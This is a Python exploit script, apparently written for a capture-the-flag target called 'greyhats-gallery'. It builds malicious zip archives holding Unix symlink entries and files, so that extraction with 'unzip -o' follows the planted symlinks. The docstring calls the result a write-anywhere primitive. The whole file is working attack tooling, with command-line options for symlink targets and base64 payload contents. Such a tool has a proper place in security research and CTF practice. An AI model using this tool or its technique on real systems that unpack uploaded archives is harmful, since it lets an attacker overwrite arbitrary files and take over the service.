#!/usr/bin/env python3
"""Build malicious zips for greyhats-gallery (Unix symlink + file entries).
unzip -o follows on-disk symlinks → write-anywhere-as-appuser primitive."""
import zipfile, io, sys

def zi_symlink(name, target):
    zi = zipfile.ZipInfo(name)
    zi.create_system = 3  # unix
    zi.external_attr = (0o120777) << 16  # symlink, 0777
    return zi, target

def zi_file(name, mode=0o100644):
    zi = zipfile.ZipInfo(name)
    zi.create_system = 3
    zi.external_attr = mode << 16
    return zi

def build(path, entries):
    """entries: list of ('sym', name, target) or ('file', name, content_bytes)."""
    with zipfile.ZipFile(path, 'w', zipfile.ZIP_DEFLATED) as z:
        for e in entries:
            if e[0] == 'sym':
                zi, tgt = zi_symlink(e[1], e[2])
                z.writestr(zi, tgt)
            else:
                z.writestr(zi_file(e[1]), e[2])
    print("wrote", path)

if __name__ == '__main__':
    # CLI: zipkit.py <out.zip> sym:<name>:<target> file:<name>:<b64content?> ...
    import base64
    out = sys.argv[1]
    entries = []
    for arg in sys.argv[2:]:
        kind, rest = arg.split(':', 1)
        if kind == 'sym':
            name, tgt = rest.split(':', 1)
            entries.append(('sym', name, tgt))
        elif kind == 'file':
            name, content = rest.split(':', 1)
            entries.append(('file', name, content.encode()))
        elif kind == 'fileb64':
            name, content = rest.split(':', 1)
            entries.append(('file', name, base64.b64decode(content)))
    build(out, entries)
